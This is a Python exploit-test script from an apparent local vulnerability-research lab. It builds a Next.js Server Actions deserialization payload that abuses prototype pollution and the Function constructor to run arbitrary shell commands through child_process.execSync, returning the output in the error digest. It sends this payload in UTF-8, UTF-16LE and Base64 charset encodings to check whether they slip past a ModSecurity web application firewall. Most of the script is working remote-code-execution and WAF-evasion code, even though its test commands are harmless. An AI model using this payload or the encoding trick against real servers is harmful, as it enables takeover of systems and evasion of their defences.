#!/usr/bin/env python3
"""
Base64 direct-to-Next.js test via docker exec.

Uses the proxy container (which is on the internal Docker network) to send
requests directly to Next.js, bypassing the WAF. Also sends through WAF for
comparison. Also checks WAF audit log.

Usage:
  python3 test_base64_via_docker.py
"""

import json, uuid, base64, subprocess, re, sys

GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
DIM    = "\033[2m"
BOLD   = "\033[1m"
RESET  = "\033[0m"

CMD = sys.argv[1] if len(sys.argv) > 1 else "id"


def _flight_fields(cmd):
    safe = cmd.replace("\\", "\\\\").replace("'", "\\'")
    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{safe}',{{timeout:5000}}).toString().trim();"
        f"throw Object.assign(new Error('NEXT_REDIRECT'),{{digest:`${{res}}`}});"
    )
    field_0 = json.dumps({
        "then":   "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value":  '{"then": "$B0"}',
        "_response": {
            "_prefix":   prefix,
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })
    return {"0": field_0, "1": '"$@0"'}


def _build_body(fields, charset_name, encode_fn):
    boundary = uuid.uuid4().hex
    parts = b""
    for name, value in fields.items():
        parts += (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n'
            f"Content-Type: text/plain; charset={charset_name}\r\n\r\n"
        ).encode("ascii")
        parts += encode_fn(value)
        parts += b"\r\n"
    parts += f"--{boundary}--\r\n".encode("ascii")
    return parts, boundary


def _parse_digest(text):
    m = re.search(r'"digest"\s*:\s*"([^"]*)"', text)
    return m.group(1) if m else None


def docker_exec_request(container, target_host, target_port, body, boundary, charset):
    """Send HTTP request via node one-liner inside a Docker container."""
    # Encode body as base64 for safe transport into the container
    body_b64 = base64.b64encode(body).decode()

    node_script = f"""
const http = require('http');
const body = Buffer.from('{body_b64}', 'base64');
const req = http.request({{
  hostname: '{target_host}',
  port: {target_port},
  path: '/',
  method: 'POST',
  headers: {{
    'Next-Action': 'x',
    'Content-Type': 'multipart/form-data; boundary={boundary}',
    'Content-Length': body.length,
  }}
}}, (res) => {{
  let data = '';
  res.on('data', (chunk) => data += chunk);
  res.on('end', () => {{
    console.log('STATUS:' + res.statusCode);
    console.log('BODY:' + data);
  }});
}});
req.on('error', (e) => console.log('ERROR:' + e.message));
req.write(body);
req.end();
"""
    # Run node inside the proxy container (which has access to the internal network)
    # The proxy container is nginx:alpine which may not have node, so use nextjs container
    result = subprocess.run(
        ["docker", "exec", "-i", container, "node", "-e", node_script],
        capture_output=True,
        timeout=15,
    )
    stdout = result.stdout.decode("utf-8", errors="replace")
    stderr = result.stderr.decode("utf-8", errors="replace")
    return stdout, stderr


print(f"\n{BOLD}{BLUE}Base64 Direct-to-Next.js Test (via docker exec){RESET}")
print(f"Command: {CMD!r}\n")

fields = _flight_fields(CMD)

# ── Test 1: UTF-8 direct (control) ──────────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 1: UTF-8 direct to Next.js (control){RESET}\n")

body, boundary = _build_body(fields, "UTF-8", lambda s: s.encode("utf-8"))
stdout, stderr = docker_exec_request(
    "vulnerability-chain-study-nextjs-1", "localhost", 3000, body, boundary, "UTF-8"
)
print(f"  {DIM}{stdout.strip()}{RESET}")
if stderr:
    print(f"  stderr: {DIM}{stderr[:200]}{RESET}")
digest = _parse_digest(stdout)
if digest:
    print(f"  {GREEN}RCE confirmed{RESET}: {CYAN}{digest}{RESET}")
else:
    print(f"  {YELLOW}No digest found{RESET}")
print()

# ── Test 2: UTF-16LE direct (control) ───────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 2: UTF-16LE direct to Next.js (control){RESET}\n")

body, boundary = _build_body(fields, "UTF-16LE", lambda s: s.encode("utf-16-le"))
stdout, stderr = docker_exec_request(
    "vulnerability-chain-study-nextjs-1", "localhost", 3000, body, boundary, "UTF-16LE"
)
print(f"  {DIM}{stdout.strip()}{RESET}")
digest = _parse_digest(stdout)
if digest:
    print(f"  {GREEN}RCE confirmed{RESET}: {CYAN}{digest}{RESET}")
else:
    print(f"  {YELLOW}No digest found{RESET}")
print()

# ── Test 3: BASE64 direct (THE KEY TEST) ────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 3: BASE64 direct to Next.js — THE KEY TEST{RESET}\n")

for cmd in ["id", "whoami", "echo hello", "hostname"]:
    fields_cmd = _flight_fields(cmd)
    body, boundary = _build_body(fields_cmd, "Base64", lambda s: base64.b64encode(s.encode("utf-8")))
    stdout, stderr = docker_exec_request(
        "vulnerability-chain-study-nextjs-1", "localhost", 3000, body, boundary, "Base64"
    )
    print(f"  Command: {BOLD}{cmd!r}{RESET}")
    print(f"  {DIM}{stdout.strip()}{RESET}")
    digest = _parse_digest(stdout)
    if digest:
        print(f"  {GREEN}BASE64 RCE CONFIRMED!{RESET}: {CYAN}{digest}{RESET}")
    else:
        print(f"  {YELLOW}No RCE{RESET}")
    if stderr:
        print(f"  stderr: {DIM}{stderr[:200]}{RESET}")
    print()

# ── Test 4: Check WAF audit log ─────────────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 4: WAF audit log (last base64 block reason){RESET}\n")

result = subprocess.run(
    ["docker", "exec", "vulnerability-chain-study-waf-1",
     "cat", "/var/log/modsecurity/modsec_audit.log"],
    capture_output=True,
    timeout=10,
)
log = result.stdout.decode("utf-8", errors="replace")
# Find the last transaction
sections = log.split("--")
# Look for rule IDs in recent entries
rule_ids = re.findall(r'id "(\d+)"', log[-5000:])
rule_msgs = re.findall(r'msg "([^"]*)"', log[-5000:])
if rule_ids:
    print(f"  Recent rule IDs triggered: {', '.join(set(rule_ids))}")
if rule_msgs:
    print(f"  Recent rule messages:")
    for msg in set(rule_msgs):
        print(f"    - {msg}")
else:
    print(f"  {DIM}No audit log entries found (or log path different){RESET}")
    print(f"  stderr: {result.stderr.decode()[:300]}")
print()

print(f"{BOLD}{'=' * 70}{RESET}")
print(f"{BOLD}Conclusion{RESET}")
print(f"  If Test 3 shows RCE: Base64 is a viable exploit encoding.")
print(f"  CRS blocks it, but AWS WAF (without CRS decode rules) may not.\n")
